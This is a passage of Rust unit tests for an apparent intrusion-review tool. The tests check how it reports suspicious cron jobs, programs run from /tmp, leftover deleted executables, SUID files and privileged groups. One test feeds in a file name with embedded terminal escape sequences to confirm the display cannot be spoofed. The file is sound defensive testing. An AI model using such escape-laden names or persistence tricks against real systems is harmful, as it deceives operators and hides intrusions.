        assert_eq!((of("dangerous-job:"), of("new-file:"), of("too-long:"), of("runs-from-tmp:")), (SHOWN + 1, SHOWN + 1, SHOWN, SHOWN));
        let all = messages(&found);
        for line in [
            "warn many-jobs:lena lena has 30 more jobs and login scripts with suspicious commands",
            "warn many-new-files:lena lena has 30 more new or changed files that start something",
            "warn many-long-files:lena lena has 10 more files that are too long to read them",
            "fail many-programs:runs-from-tmp 50 more programs run from a folder where every account may write",
            "warn odd-name:/etc/profile.d/a?b.sh /etc/profile.d/a?b.sh has a line break in its name, or something that is no text: sq does not read it",
        ] {
            assert!(all.iter().any(|m| m.replace("%3F", "?") == line), "{line}\n{all:?}");
        }
        assert!(all.iter().any(|m| m.starts_with("fail dangerous-job:/etc/cron.d/z ")));
    }

    #[test]
    fn test_still_running_after_an_update() {
        let gone = |exe: &str, cgroup: &str| Process { deleted: true, gone: true, cgroup: cgroup.into(), ..program(exe, 0, 9 * DAY) };
        let mut s = healthy();
        s.processes.extend([gone("/opt/app/server", ""), gone("/usr/local/bin/web", WEB)]);
        s.containers = BTreeMap::from([(container_id(WEB).unwrap().to_string(), "shop".to_string())]);
        let mut f = Vec::new();
        review_programs(&s, &mut f);
        assert_eq!(
            messages(&f),
            [
                "info  still running although the program file is gone: server, web in the container shop (normal after an update or a removal, until it is restarted)"
            ]
        );
        // the container is a part of the key
        s.processes = vec![Process { cgroup: WEB.into(), ..program("/tmp/x", 0, 2 * HOUR) }];
        f.clear();
        review_programs(&s, &mut f);
        assert_eq!(messages(&f), ["fail runs-from-tmp:shop:x x runs from /tmp (in the container shop, for 2 hours)"]);
    }

    #[test]
    fn test_show_and_summary() {
        let mut s = recorded(healthy());
        s.processes.push(program("/tmp/x", 33, 2 * HOUR));
        s.special.push(suid("/opt/vendor/agent"));
        let shown = plain(&render_show(&s));
        for line in [
            "  programs          3 run, 1 from an odd place",
            "                    x runs from /tmp (as www-data, for 2 hours)",
            "  ld.so.preload     empty",
            "  SUID programs     3",
            "                    /opt/vendor/agent no package",
            "  can log in        lena, postgres, root (uid 0)",
            "  strong groups     sudo: lena",
            "  baseline          2026-12-24 (/var/lib/sq/baseline.json)",
        ] {
            assert!(shown.lines().any(|l| l.trim_end() == line), "{line}\n{shown}");
        }
        assert!(shown.contains(LENA_ID) && shown.contains("/etc/cron.d/backup"));
        assert!(!shown.contains("directory service"));
        // what is as its package brought it is not listed
        assert!(!shown.contains("/etc/sudoers"));
        assert!(plain(&render_show(&IntrusionState::default())).contains("needs root"));
        let now = healthy().snapshot();
        let summary: Vec<String> = summary(&now).into_iter().map(|(label, value)| format!("{label}: {value}")).collect();
        assert_eq!(summary[0], "SSH keys: lena 1");
        assert_eq!(summary[2], "strong groups: root (root), sudo (lena)");
        // people decide with this list: a name must not change what stands there
        let mut s = healthy();
        s.files.push(file("/home/lena/.config/systemd/user/a\u{1b}[1A\u{1b}[2Kb.service", "[Service]\nExecStart=/opt/x\n"));
        let summary: Vec<String> = self::summary(&s.snapshot()).into_iter().map(|(_, value)| value).collect();
        assert!(summary[3].contains("a?[1A?[2Kb.service"), "{summary:?}");
        assert_eq!(
            counts(&now),
            "1 SSH key, 3 accounts that can log in, 3 files (cron, services, sudo, login rules) and 0 SUID programs or login modules outside the packages"
        );
    }
}
